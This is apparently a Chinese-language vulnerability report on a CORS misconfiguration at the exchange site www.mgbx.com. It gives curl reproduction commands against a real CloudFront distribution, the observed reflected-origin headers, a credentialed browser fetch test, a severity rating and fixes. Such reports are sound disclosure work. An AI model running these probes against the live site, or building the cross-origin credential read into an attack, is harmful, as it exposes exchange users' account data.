# www.mgbx.com：/uc/* 与 /pro/* 全前缀 CORS 任意 Origin 反射 + 允许携带凭据

> 同类平台对照：本知识库另有 `shieldedges-边缘交易所网关-cors-任意-origin-反射-allow-credentials-tr`
> （task16 / www.tgbit.com / 23.145.196.2，ShieldEdges 边缘）。本条为**不同靶标**（CloudFront 前置，
> 需 Host 头命中），且关键差异在于登录 token 以 `Domain=.mgbx.com; SameSite=None` 的 Cookie 下发
> ——不像 Barong 条目那样依赖「同站」前提。

## 1. 前置条件

- 目标 `www.mgbx.com` 的 `/uc/*`（用户中心）与 `/pro/*`（产品/配置）由同一后端服务处理。
- 受害者浏览器已登录（token 以 Cookie 形式存在）。
- 测试机若被出口 ISP 按域名封锁：改用其 CloudFront 分发域名 + `Host: www.mgbx.com` 头，
  与浏览器访问是同一分发/同一行为。
- **必须直连、不要走本地代理**，否则 Origin 可能被改写、响应头可能被剥离。

## 2. 复现请求

### 2.1 预检（Origin: null 也要测）

```bash
curl -sS -D - -o /dev/null -X OPTIONS \
  'https://dhn6190dw6kjc.cloudfront.net/uc/u/user/infos' \
  -H 'Host: www.mgbx.com' \
  -H 'Origin: null' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization,content-type'
```

实测回显（HTTP/2 200）：

```
access-control-allow-origin: null
access-control-allow-credentials: true
access-control-allow-methods: GET
access-control-allow-headers: authorization, content-type
access-control-expose-headers: Set-Cookie
```

另一发预检（POST + 自定义头）：

```bash
curl -sS -D - -o /dev/null -X OPTIONS \
  'https://dhn6190dw6kjc.cloudfront.net/uc/p/webauthn/p/login/start' \
  -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com' \
  -H 'Access-Control-Request-Method: POST' -H 'Access-Control-Request-Headers: content-type'
# → 200, allow-methods: POST, allow-headers: content-type, ACAO 反射, ACAC: true
```

### 2.2 业务接口（任意 Origin 逐字反射）

```bash
curl -sS -D - 'https://dhn6190dw6kjc.cloudfront.net/uc/p/name/judge?userName=x&countryCode=86&geetest=x' \
  -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com'
```

实测（HTTP/2 200）：

```
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
access-control-expose-headers: Set-Cookie
vary: Origin

{"code":-1,"msg":"Interval Service Error","data":null}
```

```bash
curl -sS -D - 'https://dhn6190dw6kjc.cloudfront.net/uc/p/country/list' \
  -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com'
# → 200 {"code":0,"msg":"success","data":[...]}，同上 CORS 头

curl -sS -D - 'https://dhn6190dw6kjc.cloudfront.net/pro/p/config/coins' \
  -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com'
# → 200 业务配置 JSON（含 maxUsdtWithdrawAmountOneDay 等），同上 CORS 头
```

### 2.3 认证 API 面（403 同样带反射头）

```bash
curl -sS -D - 'https://dhn6190dw6kjc.cloudfront.net/uc/u/user/infos' \
  -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com'
```

实测：无 Cookie / 伪 Cookie / 伪 Authorization 三组结果一致 —— `HTTP/2 403` 空体，但响应头仍是

```
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
x-cache: Error from cloudfront
```

→ 反射是无条件中间件行为，覆盖整个认证 API 面，不是某条路由的个别配置。

### 2.4 阴性对照（必做）

```bash
for p in / /robots.txt /zzz-nonexistent; do
  curl -sS -D - -o /dev/null "https://dhn6190dw6kjc.cloudfront.net$p" \
    -H 'Host: www.mgbx.com' -H 'Origin: https://evil.example.com' | grep -i access-control
done
```

实测：三者均**无**任何 `access-control-*` 头 → 排除 CloudFront 全局响应头策略，
定位到 `/uc`、`/pro` 后端（Spring CORS 过滤器）。

## 3. 凭据载体（决定真实可利用性）

前端 chunk 中：

- 请求拦截器：`headers.Authorization = storage.get("token")`
- 登录成功 `setTicAndUc` → `setSharedCookie("token", token)`，即
  `document.cookie = 'token=<REDACTED>; path=/; domain=.mgbx.com; secure; SameSite=None;'`

`SameSite=None; Secure` 意味着**任意跨站页面**的 `fetch(..., {credentials:'include'})`
都会被浏览器带上该 Cookie（不再需要同站子域）。跨源读取的唯一残余依赖是：
后端 `/uc/u/*` 是否接受 Cookie 形式的认证（前端同时以 Authorization 头发送 token，
攻击者读不到目标 localStorage，只有 Cookie 这条线可用）。

## 4. 判据

1. `Access-Control-Allow-Origin` 与请求 Origin **逐字相同**（不是 `*`）；
2. `Access-Control-Allow-Credentials: true`；
3. `Access-Control-Expose-Headers` 含 `Set-Cookie`；
4. 预检回显任意 `Access-Control-Request-Headers` / `-Method`，`Origin: null` 同样反射；
5. 无路由 / 401 / 403 响应也带同样头（证明是全局策略）；
6. 阴性对照路径无 CORS 头。

浏览器层（有有效账号时补测）：

```js
await fetch('https://www.mgbx.com/uc/u/user/infos', {credentials:'include'})
// 期望 status=200、type='cors'、可 JSON.parse 出用户资料
```

## 5. 影响与定级

- 已证实：任意站点 JS 可跨源**发起**带凭据请求，并读取响应状态、响应体（对 /uc、/pro 全部公开接口），
  预检全放行意味着自定义头（authorization、content-type）也不受阻。
- 定 medium 的原因：受测环境无有效账号，「用有效 token 读到用户数据」这一步未闭环；
  若后续证实 Cookie 可替代 Authorization 头通过 `/uc/u/*` 鉴权，则直接升 high
  （SameSite=None 已具备任意跨站携带条件）。

## 6. 修复建议

- Origin 严格白名单精确匹配（禁止回显、禁止前后缀/正则匹配）；
- 非白名单源不返回 ACAO/ACAC；
- 去掉 `Access-Control-Expose-Headers: Set-Cookie`，禁止 JS 读取 Set-Cookie；
- token Cookie 改 `SameSite=Lax/Strict` + `__Host-` 前缀，并优先只走 Authorization 头；
- 敏感接口叠加 CSRF token 校验，不只依赖 CORS。